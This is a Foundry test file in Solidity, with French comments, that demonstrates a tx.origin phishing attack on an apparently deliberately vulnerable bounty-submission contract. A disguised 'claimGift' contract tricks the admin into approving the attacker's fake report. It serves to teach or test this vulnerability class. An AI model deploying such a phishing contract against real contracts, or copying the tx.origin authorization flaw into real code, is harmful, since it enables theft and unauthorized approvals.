// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";
import {BountySubmissions} from "../../src/vulnerable/BountySubmissions.sol";

// Contrat piege de l'attaquant : il se presente comme un "cadeau"
contract TxOriginPhishingVuln {
    BountySubmissions public target;
    uint256 public reportId;

    constructor(address _target, uint256 _reportId) {
        target = BountySubmissions(_target);
        reportId = _reportId;
    }

    function claimGift() external {
        // En secret, il valide le faux rapport de l'attaquant
        target.approveReport(reportId);
    }
}

contract TxOriginVulnerableTest is Test {
    BountySubmissions submissions;
    TxOriginPhishingVuln phishing;

    address admin = makeAddr("admin");
    address attacker = makeAddr("attacker");
    uint256 fakeReportId;

    function setUp() public {
        vm.prank(admin);
        submissions = new BountySubmissions(); // admin = adresse "admin"

        vm.prank(attacker);
        fakeReportId = submissions.submitReport(1); // faux rapport de l'attaquant

        phishing = new TxOriginPhishingVuln(address(submissions), fakeReportId);
    }

    function test_phishingApprovesFakeReport() public {
        // 1. L'attaquant seul ne peut pas valider son rapport
        vm.prank(attacker);
        vm.expectRevert("Not admin");
        submissions.approveReport(fakeReportId);

        // 2. L'admin est trompe et appelle le contrat piege
        //    (prank avec 2 arguments : msg.sender ET tx.origin = admin)
        vm.prank(admin, admin);
        phishing.claimGift();

        // 3. Le faux rapport est valide : attaque reussie
        (,, bool approved) = submissions.reports(fakeReportId);
        assertTrue(approved);
    }
}

